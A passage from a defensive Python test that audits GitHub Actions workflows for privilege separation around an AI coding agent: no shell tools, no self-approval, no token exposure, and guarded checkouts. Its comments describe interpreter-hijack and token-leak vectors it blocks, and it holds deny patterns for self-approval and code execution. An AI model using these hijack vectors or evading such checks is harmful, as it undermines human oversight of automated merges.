#!/usr/bin/env python3
"""Política de segurança dos workflows da Central de Autonomia (teste estático).

Lê os YAML reais e falha se alguém (pessoa ou IA) afrouxar a separação de privilégios:
quem tem credencial, quem executa código, de onde vem o patch e como o merge acontece.
Uso: python3 tests/seguranca/workflow_policy_test.py   (também roda pelo pytest)
"""
# Auditoria 10 (A10-04): antes de importar qualquer módulo do disco, o processo se reexecuta isolado (-I: sem PYTHON*,
# sem site do usuário, sem o diretório do script no caminho), sem gravar bytecode (-B) e com o cache de bytecode num
# caminho que não pode existir (-X pycache_prefix): um .pyc plantado em __pycache__, um PYTHONPATH/PYTHONSTARTUP ou um
# módulo com nome da biblioteca padrão ao lado do script não carregam. os e sys não vêm do disco (sys é embutido, os é
# congelado no interpretador). Importado como módulo (pelo autoteste), só fixa o cache de bytecode.
# Auditoria 12 (A12-04): isto é a SEGUNDA barreira. Chamado como "python3 script", o site já rodou antes desta linha
# (usercustomize, .pth do usuário, sitecustomize por PYTHONPATH): por isso os workflows chamam o interpretador
# absoluto já com -I -B -X pycache_prefix (variável PY), e o executor faz o mesmo com os filhos (PY_FILHO).
import os
import sys
_SEM_BYTECODE = "/dev/null/sem-bytecode"
if __name__ == "__main__" and not (sys.flags.isolated and sys.flags.dont_write_bytecode and sys.pycache_prefix == _SEM_BYTECODE):
    os.execv(sys.executable, [sys.executable, "-I", "-B", "-X", "pycache_prefix=" + _SEM_BYTECODE, os.path.abspath(__file__), *sys.argv[1:]])
sys.dont_write_bytecode = True
sys.pycache_prefix = _SEM_BYTECODE
# Auditoria 12 (A12-06): os módulos do próprio mecanismo (.github/ops e tests/seguranca deste repositório) são
# resolvidos POR CAMINHO, antes de qualquer outra busca: um homônimo no site-packages, num sys.path manipulado ou ao
# lado do script nunca os substitui. Nomes da biblioteca padrão (e yaml, que tem carregador próprio) ficam de fora:
# um json.py plantado nessas pastas não é mapeado.
if not any(getattr(_b, "_nexo_confiaveis", False) for _b in sys.meta_path):
    import importlib.abc as _abc
    import importlib.util as _iu

    class _Confiaveis(_abc.MetaPathFinder):
        _nexo_confiaveis = True

        def __init__(self, mapa):
            self.mapa = mapa

        def find_spec(self, nome, caminho=None, alvo=None):
            p = self.mapa.get(nome)
            return _iu.spec_from_file_location(nome, p) if p else None

    _raiz = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
    _mapa = {}
    for _d in (os.path.join(_raiz, ".github", "ops"), os.path.join(_raiz, "tests", "seguranca")):
        for _n in (sorted(os.listdir(_d)) if os.path.isdir(_d) else []):
            _m = _n[:-3]
            if _n.endswith(".py") and _m.isidentifier() and _m not in sys.stdlib_module_names and _m != "yaml" and os.path.isfile(os.path.join(_d, _n)):
                _mapa.setdefault(_m, os.path.join(_d, _n))
    sys.meta_path.insert(0, _Confiaveis(_mapa))
import io
import os
import subprocess
import re
import sys
import tokenize
import hashlib
import json
import tempfile

sys.path.append(os.path.join(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))), ".github", "ops"))  # A10-04: depois da biblioteca padrão (um json.py plantado aqui não a substitui)
import yaml_fixado  # noqa: E402
yaml = yaml_fixado.carregar()  # A10-09: a versão fixada, conferida pelo sha256 (nunca a do sistema)

ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
# NEXO_RAIZ_POLITICA: outra cópia do repositório (só para o autoteste deste arquivo provar que um comentário não satisfaz
# nenhuma verificação). Sem a variável, sempre o repositório real.
ROOT = os.environ.get("NEXO_RAIZ_POLITICA") or ROOT
WF = os.path.join(ROOT, ".github", "workflows")
OPS = os.path.join(ROOT, ".github", "ops")
EXEC = re.compile(r"\b(npm (ci|i|install|run|test|exec)|npx|node |tsx|yarn|pnpm)\b")
passed = failed = 0


# Auditoria 8 (N9): as verificações de texto olham só o CÓDIGO, nunca comentários. Antes, um "# sudo -E env -u
# LIBERACAO_TOKEN" num passo que já não fazia isso satisfazia a verificação.
def codigo_shell(script):
    """O script sem comentários (# no início de uma palavra, fora de aspas) e com as continuações de linha (\\) juntadas."""
    out, linha_atual = [], []
    for linha in (script or "").splitlines():
        res, aspas, i, ant = [], None, 0, " "
        while i < len(linha):
            c = linha[i]
            if aspas:
                res.append(c)
                if c == "\\" and aspas == '"' and i + 1 < len(linha):
                    res.append(linha[i + 1])
                    i += 1
                elif c == aspas:
                    aspas = None
            elif c in "'\"":
                aspas = c
                res.append(c)
            elif c == "#" and ant in " \t;|&()":
                break
            else:
                res.append(c)
            ant = c
            i += 1
        texto = "".join(res).rstrip()
        if texto.endswith("\\"):
            linha_atual.append(texto[:-1])
            continue
        out.append("".join(linha_atual) + texto)
        linha_atual = []
    if linha_atual:
        out.append("".join(linha_atual))
    return "\n".join(l for l in out if l.strip())


def codigo_py(fonte):
    """Fonte Python com comentários e docstrings/strings soltas apagados (trocados por espaços, sem mexer no resto)."""
    linhas = fonte.splitlines(keepends=True)
    toks = list(tokenize.generate_tokens(io.StringIO(fonte).readline))
    apagar, inicio_de_linha = [], True
    for i, t in enumerate(toks):
        if t.type == tokenize.COMMENT:
            apagar.append(t)
        elif t.type == tokenize.STRING and inicio_de_linha:
            seg = next((x for x in toks[i + 1:] if x.type not in (tokenize.NL, tokenize.COMMENT)), None)
            if seg is None or seg.type in (tokenize.NEWLINE, tokenize.ENDMARKER):
                apagar.append(t)   # string solta (docstring): não é código
        if t.type not in (tokenize.COMMENT, tokenize.NL):
            inicio_de_linha = t.type in (tokenize.NEWLINE, tokenize.INDENT, tokenize.DEDENT)
    for t in apagar:
        (l0, c0), (l1, c1) = t.start, t.end
        for n in range(l0, l1 + 1):
            linha = linhas[n - 1]
            a = c0 if n == l0 else 0
            b = c1 if n == l1 else len(linha.rstrip("\n"))
            linhas[n - 1] = linha[:a] + " " * (b - a) + linha[b:]
    return "".join(linhas)


def run_de(passo):
    return codigo_shell((passo or {}).get("run", ""))


def load(name):
    return yaml.safe_load(open(os.path.join(WF, name), encoding="utf-8"))


def text(x):
    return yaml.dump(x, allow_unicode=True)


def check(name, cond, detalhe=""):
    global passed, failed
    if cond:
        passed += 1
        print("  ✓", name)
    else:
        failed += 1
        print("  ✗", name, ("— " + str(detalhe)) if detalhe else "")


def steps_with(job, needle):
    return [s.get("name") or s.get("uses") for s in job["steps"] if needle in text(s)]


def trigger(wf):
    return wf.get("on") or wf.get(True)  # o YAML lê "on:" como True


def only_dispatch(wf, inputs):
    t = trigger(wf)
    return isinstance(t, dict) and list(t) == ["workflow_dispatch"] and sorted((t["workflow_dispatch"] or {}).get("inputs", {})) == sorted(inputs)


def main_only(job):
    return job.get("if", "").replace(" ", "") == "${{github.ref=='refs/heads/main'}}"


def steps_text(job):
    return "\n".join(run_de(s) for s in job["steps"])


# 27ª etapa (tempo da CI): os jobs do ci.yml que o agregador "testes" exige, na ordem do arquivo
CI_JOBS = ("tipos", "guardioes-base", "guardioes-nivel1", "guardioes-a14", "isolado", "pg17")
GUARDIOES_JOBS = ("guardioes-base", "guardioes-nivel1", "guardioes-a14")
PASSOS_PESADOS = {"Testes guardiões (versão da main)": 8, "Testes guardiões da própria branch (PR de pessoa que muda a segurança)": 12,
                  "Testes isolados (camadas A, B e C)": 25, "Migração da Central no PostgreSQL 17.11 (mesma versão da produção)": 10}


def suites_do_passo(r):
    """As suítes passadas ao executor num passo "executar_testes.py guardioes <saída> [$BASE] suíte..." (código, sem comentários)."""
    m = re.search(r"executar_testes\.py guardioes (\S+)((?: \S+)*)\s*$", " ".join(codigo_shell(r).split()))
    return [x for x in (m.group(2).split() if m else []) if x != "$BASE"]


def rodar_agregador(run, resultados):
    """Executa o passo do agregador num bash limpo, com os resultados dados, e devolve o código de saída."""
    amb = {"PATH": "/usr/bin:/bin", **{k: v for k, v in resultados.items()}}
    return subprocess.run(["/bin/bash", "-c", run], env=amb, capture_output=True, text=True, timeout=30).returncode


def agregador_ci(cj):
    """O check obrigatório "testes" só aprova com sucesso em TODOS os jobs (falha, cancelamento, ignorado ou ausente reprovam)."""
    t = cj.get("testes", {})
    passos = t.get("steps", [])
    env = (passos[0].get("env") or {}) if len(passos) == 1 else {}
    esperado_env = {"R_" + j.upper().replace("-", "_"): "${{ needs.%s.result }}" % j for j in CI_JOBS}
    check("ci/testes: espera todos os jobs e roda mesmo quando algum falha ou é cancelado (always), para então reprovar",
          t.get("needs") == list(CI_JOBS) and t.get("if") == "${{ always() }}" and "continue-on-error" not in t
          and len(passos) == 1 and "continue-on-error" not in passos[0] and env == esperado_env and not any("uses" in p_ for p_ in passos), f"{t.get('needs')} {t.get('if')} {env}")
    check("ci/testes: o agregador não executa código do repositório (sem checkout, só os resultados)", t.get("permissions") == {"contents": "read"} and len(passos) == 1)
    run = run_de(passos[0]) if passos else "exit 0"
    todos = {k: "success" for k in esperado_env}
    check("ci/testes: todos com sucesso → aprova", rodar_agregador(run, todos) == 0)
    for k in esperado_env:
        for r_ in ("failure", "cancelled", "skipped", "", "neutral", "Success"):
            check(f"ci/testes: {k}={r_ or '(ausente)'} e os demais com sucesso → reprova", rodar_agregador(run, {**todos, k: r_}) != 0)
        sem = {x: v for x, v in todos.items() if x != k}
        check(f"ci/testes: {k} sem variável → reprova", rodar_agregador(run, sem) != 0)
    for nj in CI_JOBS:
        j = cj.get(nj, {})
        check(f"ci/{nj}: sem continue-on-error no job e sem condição que o deixe ignorado", "continue-on-error" not in j and "if" not in j and "needs" not in j)


def checkout_ok(job):
    cos = [s for s in job["steps"] if str(s.get("uses", "")).startswith("actions/checkout")]
    return bool(cos) and all((s.get("with") or {}).get("persist-credentials") is False for s in cos)


def run_all():
    global passed, failed
    passed = failed = 0
    print("# Política dos workflows")
    every = {f: open(os.path.join(WF, f), encoding="utf-8").read() for f in os.listdir(WF) if f.endswith((".yml", ".yaml"))}
    check("nenhum workflow usa pull_request_target", not any("pull_request_target" in t for t in every.values()))
    check("nenhum workflow tem token de retorno no payload", not any("callback_token" in t for t in every.values()))
    check("nenhum workflow usa Claude Code @latest", not any("claude-code@latest" in t for t in every.values()))
    ops = {k: v for k, v in every.items() if k.startswith("ops-")}
    check("ops: nenhum workflow aceita repository_dispatch (payload livre)", not any("repository_dispatch" in t for t in ops.values()))
    check("ops: nenhum workflow recebe URL de retorno de fora", not any("callback_url" in t.lower() for t in ops.values()))
    check("ops: nenhum workflow lê dados do evento além das entradas declaradas", not any("client_payload" in t for t in ops.values()))
    check("nenhum workflow pede permissão de administração", not any(re.search(r"administration\s*:", t) for t in every.values()))
    check("nenhum merge com --admin (furar a proteção)", not any("--admin" in t for t in every.values()))
    scripts = {f: open(os.path.join(OPS, f), encoding="utf-8").read() for f in os.listdir(OPS) if f.endswith(".py")}
    aprova = re.compile(r"pr\s+review|--approve|/reviews\b|\"event\"\s*:\s*\"APPROVE\"|APPROVE")
    check("nenhum workflow ou script da Central aprova PR (o agente não aprova a própria alteração)",
          not any(aprova.search(t) for t in list(every.values()) + list(scripts.values())))
    central = open(os.path.join(OPS, "central.py"), encoding="utf-8").read()
    check("central.py: endereço da Central fixo, https, sem variável de ambiente",
          re.search(r'^CENTRAL_URL = "https://[a-z0-9.-]+"$', central, re.M) is not None and "environ.get(\"CENTRAL" not in central and "CALLBACK_URL" not in central)

    a = load("ops-autofix.yml")
    j = a["jobs"]
    check("autofix: sem permissão no nível do workflow", a.get("permissions") == {})
    check("autofix: só workflow_dispatch com o ID da investigação", only_dispatch(a, ["investigation_id"]))
    check("autofix: só roda a versão da main", main_only(j["inicio"]))
    check("autofix: primeiro passo útil é o portão da Central", "gate.py investigar" in steps_text(j["inicio"]))
    check("autofix: tarefa vem do portão (artefato), não do evento", "github.event" not in text(a))
    check("autofix: versão do Claude Code fixa", re.fullmatch(r"\d+\.\d+\.\d+", str(a["env"]["CLAUDE_CODE_VERSION"])) is not None)

    inv = j["investigar"]
    check("investigar: só contents: read", inv["permissions"] == {"contents": "read"})
    check("investigar: checkout sem credencial salva", checkout_ok(inv))
    check("investigar: nunca usa o token do GitHub", "github.token" not in text(inv) and "GH_TOKEN" not in text(inv))
    check("investigar: sem URL de retorno", "callback" not in text(inv).lower())
    check("investigar: token da IA só nos passos da IA e da verificação de vazamento",
          steps_with(inv, "secrets.CLAUDE_CODE_OAUTH_TOKEN") == ["Claude Code investiga (sem executar código)", "Verificar vazamento do token da IA (texto, base64 e hex)"])
    claude = next(s for s in inv["steps"] if s.get("name") == "Claude Code investiga (sem executar código)")
    tools_line = next(l for l in run_de(claude).splitlines() if l.strip().startswith('TOOLS=('))
    check("investigar: IA sem nenhuma ferramenta de shell", "Bash" not in tools_line and "Bash(" not in run_de(claude).split("--disallowedTools")[0].split("TOOLS=")[-1])
    check("investigar: Bash explicitamente proibido", '--disallowedTools "Bash"' in run_de(claude))
    check("investigar: sem configurações do repositório nem MCP", "--setting-sources user" in run_de(claude) and "--strict-mcp-config" in run_de(claude))
    patch = next(s for s in inv["steps"] if str(s.get("name", "")).startswith("Gerar o patch"))
    check("investigar: patch gerado sem token no ambiente", "secrets" not in text(patch))
    check("investigar: .git original reposto antes de qualquer git", run_de(patch).index("cp -a /tmp/git-original .git") < run_de(patch).index("git -c core.fsmonitor=false add"))
    check("investigar: IA não edita testes guardiões nem a Central", all(x in run_de(claude) for x in ('"Edit(./tests/seguranca/**)"', '"Write(./tests/seguranca/**)"', '"Edit(./src/lib/ops/**)"', '"Write(./src/lib/ops/**)"', '"Edit(./.github/**)"')))
    names = [s.get("name") for s in inv["steps"]]
    check("investigar: .git guardado ANTES da IA", names.index("Guardar o .git original (a IA não pode influenciar os comandos git seguintes)") < names.index("Claude Code investiga (sem executar código)"))

    val = j["validar"]
    check("validar: só contents: read (executa o código do patch)", val["permissions"] == {"contents": "read"})
    check("validar: checkout sem credencial salva", checkout_ok(val))
    check("validar: nenhum segredo nem token", "secrets." not in text(val) and "github.token" not in text(val) and "id-token" not in text(val))
    vn = [s.get("id") or s.get("name") or s.get("uses") for s in val["steps"]]
    ISO = "Testes isolados (camadas A, B e C)"
    check("validar: valida o patch antes de instalar, aplicar e testar", vn.index("patch") < vn.index("aplicar") < vn.index(ISO))
    check("validar: tipos e lint antes dos testes que executam código", vn.index("Typecheck") < vn.index("Lint") < vn.index(ISO))
    gstep = next((s for s in val["steps"] if s.get("name") == "Testes guardiões da main"), None)
    check("validar: tem o passo dos testes guardiões da main", gstep is not None)
    check("validar: guardiões e área de confiança repostos do commit da main", gstep is not None and "checkout ${{ github.sha }} -- tests/seguranca .github" in run_de(gstep) and "git diff --quiet ${{ github.sha }} -- tests/seguranca .github" in run_de(gstep))
    check("validar: guardiões rodam antes dos testes que executam código do patch", gstep is not None and vn.index("Testes guardiões da main") < vn.index(ISO) and vn.index("aplicar") < vn.index("Testes guardiões da main"))
    check("validar: guardiões incluem política, validador, workflows e publicação", gstep is not None and all(x in run_de(gstep) for x in ("politica_test.py", "validate_patch_test.py", "workflow_policy_test.py", "publicar_test.py")))
    check("validar: sha e árvore vêm de passos anteriores aos testes", val["outputs"]["sha256"].startswith("${{ steps.patch.") and val["outputs"]["tree"].startswith("${{ steps.aplicar."))
    # PR #7 — integridade dos testes: área isolada do executor confiável é a única fonte do resultado
    istep = next((s for s in val["steps"] if s.get("name") == ISO), {"run": ""})
    check("validar: guardiões do host não executam código do patch (sem test:guardioes, sem npm)",
          "test:guardioes" not in (gstep or {}).get("run", "") and "npm" not in (gstep or {}).get("run", ""))
    check("validar: testes que executam código do patch só pela área isolada, com os testes da main como referência",
          "$PY .github/ops/executar_testes.py isolado" in run_de(istep) and "--confiavel-sha ${{ github.sha }} --origem agente --conferir-main origin" in run_de(istep)
          and "/usr/bin/sudo -n /usr/bin/env -i " in run_de(istep))
    depois = val["steps"][vn.index("aplicar"):]
    check("validar: depois de aplicar o patch, nenhum teste roda fora do executor (npm test, tsx, node --test)",
          not any(re.search(r"npm (run )?test|\btsx\b|node --test", s.get("run", "")) for s in depois))
    check("validar: um único passo decide os testes que executam código do patch",
          sum(1 for s in depois if "executar_testes.py isolado" in run_de(s)) == 1 and not any(s.get("name") in ("Testes unitários", "Testes de banco") for s in depois))
    check("validar: o executor usado é o da main (reposto antes, no passo dos guardiões)", vn.index("Testes guardiões da main") < vn.index(ISO))

    pub = j["publicar"]
    check("publicar: permissões exatas", pub["permissions"] == {"contents": "write", "pull-requests": "write", "actions": "write", "id-token": "write"})
    check("publicar: checkout sem credencial salva", checkout_ok(pub))
    check("publicar: não executa nada (sem npm, npx, node)", not any(EXEC.search(s.get("run", "")) for s in pub["steps"]))
    check("publicar: não instala Node", not any(str(s.get("uses", "")).startswith("actions/setup-node") for s in pub["steps"]))
    check("publicar: token do GitHub só no passo do PR", steps_with(pub, "github.token") == ["Enviar a branch, abrir o PR e disparar a CI obrigatória"])
    ap = run_de(next(s for s in pub["steps"] if s.get("id") == "aplicar"))
    check("publicar: confere o sha256 testado", '"$SHA" = "$TESTED_PATCH"' in ap)
    check("publicar: confere a árvore testada", '"$(git write-tree)" = "$TESTED_TREE"' in ap)
    check("publicar: só publica se validar passou", '[ "$VALIDAR" != "success" ]' in ap)
    check("publicar: commit sem hooks", "core.hooksPath=/dev/null" in ap and "--no-verify" in ap)
    pr = run_de(next(s for s in pub["steps"] if s.get("id") == "pr"))
    check("publicar: PR precisa apontar para o commit testado", '[ "$HEAD" = "$TESTED_SHA" ]' in pr)
    check("publicar: nunca empurra para a main", not re.search(r"refs/heads/main|HEAD:main|origin main", pr))
    check("publicar: dispara a CI obrigatória", "gh workflow run ci.yml" in pr)
    check("publicar: nunca faz merge", "merge" not in pr)
    check("inicio: sem segredos", "secrets." not in text(j["inicio"]))

    r = load("ops-rollback.yml")
    rv = r["jobs"]["reverter"]
    rt = steps_text(rv)
    check("rollback: só workflow_dispatch com o ID da investigação", only_dispatch(r, ["investigation_id"]))
    check("rollback: só roda a versão da main", main_only(rv))
    rnames = [s.get("name") or s.get("uses") for s in rv["steps"]]
    portao = next(i for i, s in enumerate(rv["steps"]) if "gate.py reverter" in run_de(s))
    check("rollback: portão da Central (2ª confirmação do dono) antes de reverter", portao < rnames.index("Reverter numa branch (sem hooks)"))
    check("rollback: commit a reverter vem do portão, não de entrada", "inputs.sha" not in text(r) and "merged_sha" in run_de(rv["steps"][portao]))
    check("rollback: sem permissão no nível do workflow", r.get("permissions") == {})
    check("rollback: não executa código do repositório", not any(EXEC.search(s.get("run", "")) for s in rv["steps"]))
    check("rollback: nunca empurra para a main", not re.search(r"HEAD:main|refs/heads/main", rt))
    mstep = run_de(next(s for s in rv["steps"] if "gh pr merge" in run_de(s)))
    check("rollback: merge só depois da CI verde", mstep.index('"completed success"') < mstep.index("gh pr merge"))
    check("rollback: merge preso ao SHA da reversão", "--match-head-commit" in mstep)
    check("rollback: checkout sem credencial salva", checkout_ok(rv))

    p = load("ops-publicar.yml")
    pj = p["jobs"]["publicar"]
    check("publicar-wf: um job só", list(p["jobs"]) == ["publicar"])
    check("publicar-wf: só workflow_dispatch com ID e ação", only_dispatch(p, ["investigation_id", "acao"]))
    check("publicar-wf: sem permissão no nível do workflow", p.get("permissions") == {})
    check("publicar-wf: permissões mínimas (actions/checks só leitura, sem administração)",
          pj["permissions"] == {"contents": "write", "pull-requests": "write", "checks": "read", "actions": "read", "id-token": "write"})
    check("publicar-wf: só roda a versão da main", main_only(pj))
    check("publicar-wf: não executa código (sem npm, npx, node)", not any(EXEC.search(s.get("run", "")) for s in pj["steps"]))
    check("publicar-wf: não instala Node", not any(str(s.get("uses", "")).startswith("actions/setup-node") for s in pj["steps"]))
    co = [s for s in pj["steps"] if str(s.get("uses", "")).startswith("actions/checkout")]
    check("publicar-wf: checkout só dos scripts, sem credencial", checkout_ok(pj) and len(co) == 1 and co[0]["with"].get("sparse-checkout") == ".github/ops")
    check("publicar-wf: nenhum git push", "git " not in steps_text(pj) and "push" not in steps_text(pj))
    pn = [s.get("name") or s.get("uses") for s in pj["steps"]]
    check("publicar-wf: portão antes da publicação", pn.index("Pedir liberação à Central (OIDC)") < pn.index("Validar o PR e publicar (ou fechar)"))
    check("publicar-wf: token do GitHub só no passo de publicar", steps_with(pj, "github.token") == ["Validar o PR e publicar (ou fechar)"])
    check("publicar-wf: sem segredos", "secrets." not in text(p))
    pubpy = codigo_py(open(os.path.join(OPS, "publicar.py"), encoding="utf-8").read())
    check("publicar.py: confere que a main está protegida", '/branches/main").get("protected") is not True' in pubpy)
    check("publicar.py: confere o commit testado", 'pr["head"]["sha"] != tested' in pubpy)
    check("publicar.py: confere os arquivos testados", "arquivos = pr_files(n)" in pubpy and "sorted(arquivos) != sorted(expected)" in pubpy)
    check("publicar.py: confere o check 'testes' do GitHub Actions", "check_name=testes" in pubpy and "ACTIONS_APP_ID = 15368" in pubpy)
    check("publicar.py: 'testes' só vale vindo do ci.yml (execução confiável)", 'CI_PATH = ".github/workflows/ci.yml"' in pubpy and 'w.get("path") == CI_PATH' in pubpy and "check_suite_id=" in pubpy)
    check("publicar.py: ci.yml do commit precisa ser idêntico ao da main", 'blob_sha(CI_PATH, sha) != main_ci' in pubpy)
    check("publicar.py: merge preso ao SHA testado, pela API de PR", '"sha": tested' in pubpy and "/pulls/{n}/merge" in pubpy)
    check("publicar.py: não mexe na proteção nem empurra commits", "/protection" not in pubpy and "git" not in pubpy.replace("github", ""))

    c = load("ci.yml")
    cj = c["jobs"]
    # 27ª etapa (tempo da CI): jobs paralelos e o agregador "testes" (check obrigatório da main)
    check("ci: jobs paralelos e o agregador 'testes' (check obrigatório da main), sem nome de exibição",
          list(cj) == [*CI_JOBS, "testes"] and not any("name" in j for j in cj.values()), list(cj))
    check("ci: só leitura", c.get("permissions") == {"contents": "read"})
    check("ci: pode ser disparada nas branches do agente", "workflow_dispatch" in (c.get("on") or c.get(True)))
    agregador_ci(cj)
    politica_28(cj, {f: load(f) for f in sorted(os.listdir(WF)) if f.endswith((".yml", ".yaml"))})
    interpretador_confiavel_28()
    portao_arvore_29()
    for nj in CI_JOBS:
        ct = cj[nj]
        check(f"ci/{nj}: checkout sem credencial salva", checkout_ok(ct))
        # Auditoria 2 do PR #7: a origem confiável é um commit da main (SHA), nunca um ref nem a própria branch
        org = next((s for s in ct["steps"] if s.get("id") == "origem"), {"run": ""})
        check(f"ci/{nj}: checkout com histórico (o commit confiável precisa estar no repositório)", (ct["steps"][0].get("with") or {}).get("fetch-depth") == 0)
        check(f"ci/{nj}: origem confiável por SHA conforme o evento (pull_request = 1º pai do merge; push = o commit; dispatch = main atual)",
              "pull_request) SHA=$(git rev-parse HEAD^1)" in run_de(org) and "push) SHA=$(git rev-parse HEAD)" in run_de(org) and "git fetch -q --no-tags origin main" in run_de(org))
        check(f"ci/{nj}: a main remota precisa ser a referência (main atualizada durante a validação reprova)",
              "git ls-remote origin refs/heads/main" in run_de(org) and '[ "$REMOTA" = "$SHA" ] ||' in run_de(org) and "--conferir-main origin" in run_de(org))
        check(f"ci/{nj}: branch do agente precisa partir da main de referência", 'git merge-base --is-ancestor "$SHA" HEAD' in run_de(org))
        check(f"ci/{nj}: nenhum checkout por nome de branch para a área de confiança", not any((s.get("with") or {}).get("path") == ".confiavel" for s in ct["steps"]))
        check(f"ci/{nj}: permissões do job", ct.get("permissions") == ({"contents": "read", "pull-requests": "read"} if nj == "isolado" else {"contents": "read"}), ct.get("permissions"))
        check(f"ci/{nj}: nenhum teste roda pelo package.json nem fora do executor",
              not any(re.search(r"npm (run )?test|\btsx\b|node --test", s.get("run", "")) for s in ct["steps"]))
        cn = [s.get("name") or s.get("run") or s.get("uses") for s in ct["steps"]]
        # 28ª etapa (A27-03): "código da branch" inclui o setup-node, o npm ci e os scripts/configurações do package.json
        rodam_codigo = [i for i, s in enumerate(ct["steps"]) if "executar_testes.py guardioes" in run_de(s) or "executar_testes.py isolado" in run_de(s)
                        or "pg17" in run_de(s) or re.search(r"\bnpm\b|\bnpx\b|\bnode\b", codigo_shell(run_de(s))) or "setup-node" in str(s.get("uses", ""))]
        if nj == "tipos":
            check("ci/tipos: tipos e lint (e nenhum teste, executor ou PostgreSQL)", "npm run typecheck" in cn and "npm run lint" in cn
                  and not any("executar_testes.py guardioes" in run_de(s) or "executar_testes.py isolado" in run_de(s) or "pg17" in run_de(s) for s in ct["steps"]))
        g = next((s for s in ct["steps"] if s.get("id") == "guardioes"), {"run": ""})
        check(f"ci/{nj}: área de confiança extraída do SHA e conferida blob a blob", 'git archive "$SHA" tests/seguranca .github' in run_de(g)
              and 'git ls-tree -r "$SHA" -- tests/seguranca .github' in run_de(g) and "git hash-object" in run_de(g) and '[ "$ESPERADO" = "$OBTIDO" ] ||' in run_de(g))
        check(f"ci/{nj}: branch do agente que mexe na área de confiança é reprovada", '= agente ] && AGENTE=true' in run_de(g) and '[ "$MUDOU" = true ] && [ "$AGENTE" = true ]' in run_de(g) and "exit 1" in run_de(g))
        check(f"ci/{nj}: guardiões da main substituem os da branch", "cp -a .confiavel/tests/seguranca tests/seguranca" in run_de(g))
        check(f"ci/{nj}: o portão roda antes de qualquer código da branch (testes, executor, PostgreSQL)",
              bool(rodam_codigo) and ct["steps"].index(g) < min(rodam_codigo) and run_de(g) == run_de(next(s for s in cj["guardioes-base"]["steps"] if s.get("id") == "guardioes")))
        if nj != "tipos":
            check(f"ci/{nj}: nenhum typecheck/lint fora do job tipos", "npm run typecheck" not in cn and "npm run lint" not in cn)
    suites_ci = []
    for nj in GUARDIOES_JOBS:
        ct = cj[nj]
        cn = [s.get("name") or s.get("run") or s.get("uses") for s in ct["steps"]]
        steps_ct = {s.get("name"): s for s in ct["steps"]}
        check(f"ci/{nj}: portão logo depois da origem (28ª etapa), guardiões da main e da branch por último, nessa ordem",
              cn[2] == "Guardiões vêm da main (o código testado não consegue trocá-los)"
              and cn[-2:] == ["Testes guardiões (versão da main)", "Testes guardiões da própria branch (PR de pessoa que muda a segurança)"], cn)
        gr = run_de(steps_ct.get("Testes guardiões (versão da main)", {}))
        br = steps_ct.get("Testes guardiões da própria branch (PR de pessoa que muda a segurança)", {})
        check(f"ci/{nj}: guardiões da main pelo executor confiável", "$PY .github/ops/executar_testes.py guardioes" in gr)
        check(f"ci/{nj}: guardiões da main só viram informação em PR de pessoa que muda a área de confiança",
              str(steps_ct["Testes guardiões (versão da main)"].get("continue-on-error")) == "${{ steps.guardioes.outputs.proprios == 'sim' }}")
        check(f"ci/{nj}: guardiões da branch são obrigatórios e só em PR de pessoa que muda a segurança", "continue-on-error" not in br and "executar_testes.py guardioes" in run_de(br)
              and br.get("if") == "steps.guardioes.outputs.proprios == 'sim'" and "rm -rf tests/seguranca && cp -a /tmp/guardioes-da-branch tests/seguranca" in run_de(br))
        sm, sb = suites_do_passo(gr), suites_do_passo(run_de(br))
        check(f"ci/{nj}: a versão da main e a da branch rodam as mesmas suítes", bool(sm) and sm == sb, f"{sm} / {sb}")
        suites_ci += sm
    import executar_testes as E
    pt = os.path.join(ROOT, "tests", "seguranca", "politica_test.py")
    partes = re.search(r"^PARTES = \(([^)]*)\)", open(pt, encoding="utf-8").read() if os.path.exists(pt) else "", re.M)
    partes = re.findall(r'"(\w+)"', partes.group(1)) if partes else []
    esperadas = sorted([f"politica_test.py:{p_}" for p_ in partes] + ["validate_patch_test.py", "workflow_policy_test.py", "publicar_test.py", "migration_ops_test.mjs"])
    check("ci: os jobs de guardiões juntos rodam cada suíte exatamente uma vez (todas as partes de politica_test.py, validador, workflows, publicação e migração)",
          partes == ["base", "nivel1", "a14"] and sorted(suites_ci) == esperadas, f"{sorted(suites_ci)} vs {esperadas}")
    check("ci: cada suíte dos guardiões existe no executor (nomes desconhecidos reprovam)", all(x in E.SUITES_HOST for x in suites_ci), [x for x in suites_ci if x not in E.SUITES_HOST])
    check("executor: a suíte 'politica_test.py' inteira continua disponível (ops-autofix) e as partes chamam o mesmo arquivo com a parte",
          E.SUITES_HOST.get("politica_test.py", [])[-1:] == ["tests/seguranca/politica_test.py"]
          and all(E.SUITES_HOST.get(f"politica_test.py:{p_}") == [*E.SUITES_HOST["politica_test.py"], p_] for p_ in partes))
    for nj in ("tipos", "isolado", "pg17"):
        ct = cj[nj]
        steps_ct = {s.get("name"): s for s in ct["steps"]}
        volta = steps_ct.get("Testes da branch de volta ao disco (o objeto testado é o commit da branch)", {})
        idx = {s.get("name"): i for i, s in enumerate(ct["steps"])}
        check(f"ci/{nj}: depois do portão o disco volta a ser o commit da branch (como no job único) e nenhum guardião roda neste job",
              run_de(volta).strip() == "rm -rf tests/seguranca && cp -a /tmp/guardioes-da-branch tests/seguranca" and volta.get("if") == "steps.guardioes.outputs.proprios == 'sim'"
              and idx.get("Guardiões vêm da main (o código testado não consegue trocá-los)", 99) + 1 == idx.get(volta.get("name"))
              and not any("executar_testes.py guardioes" in run_de(s) for s in ct["steps"]))
    iso = {s.get("name"): s for s in cj["isolado"]["steps"]}.get("Testes isolados (camadas A, B e C)", {"run": ""})
    check("ci: testes que executam código da branch só pela área isolada (obrigatória)",
          "executar_testes.py isolado" in run_de(iso) and "sudo" in run_de(iso) and "continue-on-error" not in iso)
    check("ci: a área isolada e o PostgreSQL rodam só nos próprios jobs",
          [nj for nj in CI_JOBS for s in cj[nj]["steps"] if "executar_testes.py isolado" in run_de(s)] == ["isolado"]
          and [nj for nj in CI_JOBS for s in cj[nj]["steps"] if "pg17/rodar.sh" in run_de(s)] == ["pg17"])
    # Auditoria 5 do PR #7: o bloqueio de integridade da 5b (código 3) nunca vira verde sem liberação explícita do dono
    cmd_exec = [l for l in run_de(iso).splitlines() if "executar_testes.py isolado" in l]
    # A12-05 (13ª etapa): ambiente vazio (env -i), PATH mínimo fixo e caminhos absolutos; antes era "sudo -E env -u
    # LIBERACAO_TOKEN PATH=$PATH python3", que levava o PATH do job (python3 plantado rodava como root)
